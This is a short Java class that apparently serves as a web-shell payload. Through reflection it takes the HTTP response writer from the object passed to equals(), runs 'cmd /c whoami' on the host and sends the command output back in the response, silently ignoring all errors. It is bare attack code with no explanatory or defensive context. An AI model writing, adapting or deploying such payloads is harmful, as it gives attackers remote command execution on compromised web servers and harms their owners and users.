public class U {
    public boolean equals(Object obj) {
        try {
            java.lang.reflect.Method gr = obj.getClass().getMethod("getResponse");
            Object resp = gr.invoke(obj);
            java.lang.reflect.Method gw = resp.getClass().getMethod("getWriter");
            java.io.PrintWriter pw = (java.io.PrintWriter) gw.invoke(resp);
            Process p = new ProcessBuilder("cmd", "/c", "whoami").start();
            java.io.BufferedReader br = new java.io.BufferedReader(
                    new java.io.InputStreamReader(p.getInputStream(), "GBK"));
            String l;
            while ((l = br.readLine()) != null) {
                pw.println(l);
            }
            pw.flush();
        } catch (Throwable t) {
        }
        return true;
    }
}
